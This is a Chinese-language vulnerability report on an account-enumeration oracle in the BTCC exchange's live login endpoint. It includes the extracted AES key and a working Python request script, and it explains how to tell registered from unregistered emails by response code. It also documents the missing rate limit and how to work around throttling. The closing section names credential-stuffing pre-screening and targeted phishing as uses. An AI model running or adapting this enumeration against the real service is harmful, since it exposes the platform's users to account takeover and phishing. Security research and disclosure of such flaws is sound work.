# BTCC /v2/user/authcenter/login 匿名账号存在性 oracle（路径级无限速）

## 前置
- 入口：https://www.btcc.com/v2/user/authcenter/login；同构宿主：kol.btcc.com / h5.btcc.com / vip.btcc.com（同一生产网关）。
- 无需账号、Cookie、token、验证码。
- 参数加密：`username` 与 `password` 都是 AES-128-ECB/PKCS7 后的 **hex**；请求头 `uuid` = AES-128-ECB(username) 的 hex。
  key = `GTS2BTCCLOGIN123`（16 字节，可从官方 APK / 前端 chunk 提取）。
- 本机有系统代理时建议每个突发用独立 Session；代理偶发 SSLError 属基础设施问题，不是目标响应。

## 加密与发包（python3 + pycryptodome）
```python
import binascii, json, requests
from Crypto.Cipher import AES
from Crypto.Util.Padding import pad

KEY = b"GTS2BTCCLOGIN123"
def h(s: str) -> str:
    return binascii.hexlify(AES.new(KEY, AES.MODE_ECB).encrypt(pad(s.encode(), 16))).decode()

H = "https://www.btcc.com"
email = "no_such_1732@qq.com"
r = requests.post(
    f"{H}/v2/user/authcenter/login",
    headers={"Content-Type": "application/json", "uuid": h(email)},
    data=json.dumps({"username": email, "password": h("WrongPass_1")}),
    timeout=15,
)
print(r.status_code, r.text)
```

## 判据（二分 oracle）
| 分支 | 响应 | 含义 |
|---|---|---|
| 阴性 | `200 {"code":"2000","msg":"账号不存在",...}` | 邮箱未注册 |
| 阳性 | `200 {"code":"10018","msg":"验证码错误",...}` | 邮箱已注册，进入口令/验证码分支 |
| 参数错 | `200 code=10000` | uuid/body 不是 AES-ECB hex 或 key 不对 |

`code=2000` 与 `code=10018` 在多台宿主上稳定区分，且互不漂移。

## 限速实测（判"漏配"而不是"网关整体无限速"）
- 单 Session，0.12s 间隔 × 40 次：40/40 HTTP 200、code=2000，无 429、无 challenge。
- 8 线程并发：13.6s 内 53 次 → 50 次 HTTP 200（其余为平台代理 SSLError），无任何 429/challenge。
- 对照组（关键）：同一时刻同一出口打 `/v2/user/checkUserIsExsit`（0.15s 间隔）→ 第 13–16 次就 `HTTP 429` + `cf-mitigated: challenge` + body `Just a moment...`。
- 降速到 3.3s 间隔 ×6，两接口在 www/kol 均 200 → 限速是频率窗口型，降速可绕过但吞吐低。
- 结论：CF 边缘限速是**路径级**的，`authcenter/login` 被漏配，可把邮箱存在性判定放大 3 倍以上并跨 4 台宿主复用。

## 复现失败的常见原因
1. 返回 `10000 参数错误`：uuid 头/body 未做 AES-128-ECB+hex，或 key 不是 `GTS2BTCCLOGIN123`。
2. 两个分支返回同一 code：目标已补 login 限速或 oracle 收敛（此时结论不成立，别再硬打）。
3. 一发就 429/challenge：命中 CF 边缘，换出口/降速重试；这不否定 oracle 本身。
4. 代理造成 SSLError/000：换独立 Session 或直连，不要计入目标响应。

## 影响与用途
零凭据、高并发地把「邮箱是否注册」放大成批量可枚举的信号；用于撞库前筛有效账号、按平台用户群做定向钓鱼。危害等级 medium（不直接接管账号）。